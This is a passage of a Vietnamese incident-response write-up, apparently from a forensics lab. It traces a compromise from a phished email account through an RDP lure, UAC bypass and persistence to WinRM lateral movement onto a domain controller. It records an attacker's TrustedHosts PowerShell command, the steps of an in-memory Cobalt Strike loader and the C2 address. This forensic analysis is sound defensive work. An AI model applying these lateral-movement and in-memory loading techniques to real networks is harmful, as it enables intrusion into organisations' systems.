### 7. Lateral Movement – Di chuyển ngang đến Domain Controller

Để chuẩn bị kết nối WinRM, attacker thêm Domain Controller vào danh sách TrustedHosts trên máy `IT01`:

```
Set-Item WSMan:\localhost\Client\TrustedHosts -Value "DC01.ad.infinitechsolutions.xyz" -Force
```

Sau đó, attacker thực hiện truy vấn DNS để xác định địa chỉ của Domain Controller và sử dụng PowerShell Remoting thông qua cmdlet `Invoke-Command` để thực thi lệnh từ xa.

Những dấu vết này cho thấy attacker đã sử dụng **Windows Remote Management (WinRM)** để di chuyển ngang từ máy trạm `IT01` sang Domain Controller `DC01`.

### 8. Payload Execution on DC – Thực thi payload trong bộ nhớ trên Domain Controller

PowerShell Script Block Logging (Event ID `4104`) trên `DC01` ghi nhận một đoạn mã có chức năng nạp và thực thi payload trực tiếp trong bộ nhớ.

Đoạn script thực hiện các thao tác:

1. Giải mã payload được nhúng dưới dạng Base64.
2. Giải mã lớp obfuscation bằng phép XOR với giá trị `0x23`.
3. Sử dụng .NET Reflection để tìm địa chỉ các Windows API cần thiết.
4. Gọi `VirtualAlloc` để cấp phát vùng nhớ với các cờ `MEM_COMMIT | MEM_RESERVE` và `PAGE_EXECUTE_READWRITE`.
5. Sao chép payload đã giải mã vào vùng nhớ vừa cấp phát.
6. Tạo delegate và gọi trực tiếp mã trong vùng nhớ đó.

Payload được trích xuất mà không cần thực thi shellcode, sau đó tính toán giá trị SHA-256:

```
SHA-256:
0EE6BC20A7F855D881CCE962DE09C77960EA5C85CA013E3D123FCE61109FF8C5
```

Kết quả phân tích tiếp theo xác định payload là Cobalt Strike Beacon.

### 9. Command and Control – Giao tiếp với máy chủ C2

Sysmon Event ID `3` ghi nhận hoạt động kết nối mạng outbound liên quan đến tiến trình beacon trên `IT01`.

Endpoint C2 được xác định là:

```
3.78.244.11:8080
```

Ngoài ra, quá trình phân tích cấu hình của payload đã xác định được giá trị `C2Server`:

```
3.78.244.11, /dot.gif
```

Trong đó:

- `3.78.244.11`: địa chỉ IP của máy chủ C2.
- `/dot.gif`: URI được beacon sử dụng trong quá trình giao tiếp HTTP với C2.

Như vậy, các dấu vết mạng và cấu hình payload cùng chỉ đến máy chủ C2 `3.78.244.11`.

---

### Tổng quan luồng tấn công

```
Thông tin đăng nhập bị rò rỉ từ nền tảng bên thứ ba
                    |
                    v
Chiếm quyền tài khoản email twhite@infinitechsolutions.xyz
                    |
                    v
Đăng nhập Roundcube từ 3.78.253.99
                    |
                    v
Triển khai chiến dịch phishing nội bộ
                    |
                    v
Phát tán file cloud zerotrust compliance.rdp
                    |
                    v
rnichols tải và mở file RDP trên IT01
                    |
                    v
Thiết lập truy cập ban đầu thông qua RDP
                    |
                    v
Triển khai payload ztssvc.exe
                    |
                    v
Thực thi Cobalt Strike Beacon
                    |
                    v
Thu thập thông tin hệ thống: whoami /groups
                    |
                    v
Vượt UAC bằng UACMe method 43
                    |
                    v
Thiết lập persistence:
- Startup folder
- Scheduled Task
- Tài khoản cục bộ trái phép
                    |
                    v
Di chuyển beacon vào System32
                    |
                    v
WinRM / Invoke-Command
                    |
                    v
Di chuyển ngang đến DC01
                    |
                    v
Thực thi payload trong bộ nhớ bằng PowerShell
                    |
                    v
Cobalt Strike Beacon trên DC01
                    |
                    v
Giao tiếp với máy chủ C2
3.78.244.11:8080
URI: /dot.gif
```

### Phạm vi ảnh hưởng (Incident Impact and Scope)

| Thành phần | Ảnh hưởng được xác định |
| --- | --- |
| Tài khoản email `twhite` | Bị chiếm quyền và sử dụng để phát tán email phishing |
| `rnichols` | Tải và thực thi tệp RDP độc hại |
| `IT01` | Bị xâm nhập qua RDP, triển khai beacon, thực hiện UAC bypass, tạo persistence và tài khoản cục bộ trái phép |
| `DC01` | Ghi nhận hoạt động di chuyển ngang, tạo tài khoản domain đáng ngờ và thực thi payload trong bộ nhớ |
| `rniclos` | Tài khoản domain trái phép được tạo trên Domain Controller |
| Máy chủ C2 | `3.78.244.11:8080`, URI `/dot.gif` |

Mặc dù bốn nhân viên đã nhận được email phishing, bằng chứng hiện có mới xác nhận `rnichols` đã tải và thực thi tệp đính kèm độc hại. Cần tiếp tục đối chiếu email telemetry và endpoint telemetry để xác định liệu những người nhận còn lại có mở email hoặc tương tác với tệp đính kèm hay không.

### Kết luận

Cuộc xâm nhập bắt đầu từ việc thông tin đăng nhập của một nhân viên bị lộ trong vụ rò rỉ dữ liệu bên thứ ba. Attacker sử dụng tài khoản email bị chiếm quyền để triển khai chiến dịch phishing nội bộ, dụ nạn nhân thực thi tệp RDP độc hại.

Sau khi xâm nhập được máy trạm `IT01`, attacker triển khai Cobalt Strike Beacon, thực hiện reconnaissance, vượt qua UAC bằng phương thức COM-based UAC bypass và thiết lập nhiều cơ chế persistence. Tiếp đó, attacker sử dụng WinRM để di chuyển ngang đến Domain Controller `DC01`, thực thi payload trực tiếp trong bộ nhớ và duy trì giao tiếp với máy chủ C2 bên ngoài.

Sự cố cho thấy một chuỗi tấn công liên hoàn, bắt đầu từ việc chiếm quyền tài khoản email, chuyển sang xâm nhập endpoint, leo thang đặc quyền, duy trì truy cập và cuối cùng là di chuyển ngang vào hạ tầng Active Directory của tổ chức.